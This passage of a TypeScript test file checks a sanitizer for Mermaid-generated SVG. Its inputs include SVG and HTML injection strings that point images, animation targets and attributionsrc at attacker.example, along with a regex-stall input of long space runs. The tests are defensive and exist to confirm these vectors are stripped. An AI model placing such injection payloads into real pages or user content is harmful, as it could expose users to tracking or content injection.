    const out = scrub(svg);
    expect(out).toBe('<svg><foreignObject><img id="url("/>)<p title=" src=https://attacker.example/x.png ">t</p></foreignObject></svg>');
    expect(out).not.toMatch(/<img[^>]*\ssrc=/);
  });

  test("a url( in a title can't swallow the markup after it", () => {
    const svg = '<svg><rect title="url(foo"><text>)</text><a href="https://fes.directory/">x</a></rect></svg>';
    expect(scrub(svg)).toBe(svg);
  });

  test("label text is never rewritten", () => {
    for (const label of ["getUrl(id)", "url(https://fes.directory/x)", "@import notes", "image-set(a)"]) {
      expect(scrub(`<svg><text>${label}</text></svg>`)).toBe(`<svg><text>${label}</text></svg>`);
    }
  });

  test("url( followed by a long run of spaces stays fast", () => {
    // The old lookahead `\s*["']?\s*#` took about 390 ms per 40,000 spaces.
    const spaces = " ".repeat(40_000);
    const started = performance.now();
    scrub(`<svg><rect style="${`url(${spaces}x `.repeat(3)}"/><style>${`url(${spaces}"x `.repeat(3)}</style></svg>`);
    expect(performance.now() - started).toBeLessThan(200);
  });

  test("animations may only target ordinary presentation attributes", () => {
    expect(scrub('<svg><g><set attributeName="xml:base" to="https://attacker.example/"/></g></svg>')).not.toContain("attacker.example");
    expect(scrub('<svg><g><set attributeName="xlink:arcrole" to="x"/></g></svg>')).not.toContain("<set");
    expect(scrub('<svg><rect><animate attributeName="opacity" values="0;1" dur="1s"/></rect></svg>')).toContain('attributeName="opacity"');
  });
});

describe("sanitizeMermaidSvg after the 1d89d40 reviews", () => {
  // Opus 5.6 review of 1d89d40.
  const scrub = (svg: string) => sanitizeMermaidSvg(svg, ORIGINS);

  test("an allowed image is written as its resolved absolute URL", () => {
    // Open in new tab has a blob: base, where `https:attacker.example/x.png`
    // would resolve to attacker.example.
    const out = scrub('<svg><image href="https:attacker.example/x.png"/><foreignObject><img src="/files/a.png"></foreignObject></svg>');
    expect(out).toContain('href="https://ai.fes.directory/attacker.example/x.png"');
    expect(out).not.toContain('"https:attacker');
    expect(out).toContain('src="https://ai.fes.directory/files/a.png"');
  });

  test("a data:image is written as it is", () => {
    expect(scrub('<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="data:image/png;base64,AAAA"/></svg>')).toBe(
      '<svg xmlns:xlink="http://www.w3.org/1999/xlink"><image xlink:href="data:image/png;base64,AAAA"/></svg>',
    );
  });

  test("attributionsrc is dropped", () => {
    const out = scrub('<svg><foreignObject><img src="https://ai.fes.directory/ok.png" attributionsrc="https://attacker.example/a"></foreignObject></svg>');
    expect(out).not.toContain("attacker.example");
    expect(out).not.toContain("attributionsrc");
  });

  test("xlink: attributes get their namespace declared on the root, for Open in new tab's XML parse", () => {
    expect(scrub('<svg width="1"><a xlink:href="#x">y</a></svg>')).toBe(
      '<svg width="1" xmlns:xlink="http://www.w3.org/1999/xlink"><a xlink:href="#x">y</a></svg>',
    );
    expect(scrub('<svg width="1"><a href="#x">y</a></svg>')).toBe('<svg width="1"><a href="#x">y</a></svg>');
  });

  test("a line break or picture in a label is closed, for the same parse", () => {
    const label = (html: string) => `<svg><foreignObject><p>${html}</p></foreignObject></svg>`;
    expect(scrub(label('Clean the coil<br>then <img src="https://ai.fes.directory/a.png"> wait<br/>'))).toBe(
      label('Clean the coil<br/>then <img src="https://ai.fes.directory/a.png"/> wait<br/>'),
    );
  });
});
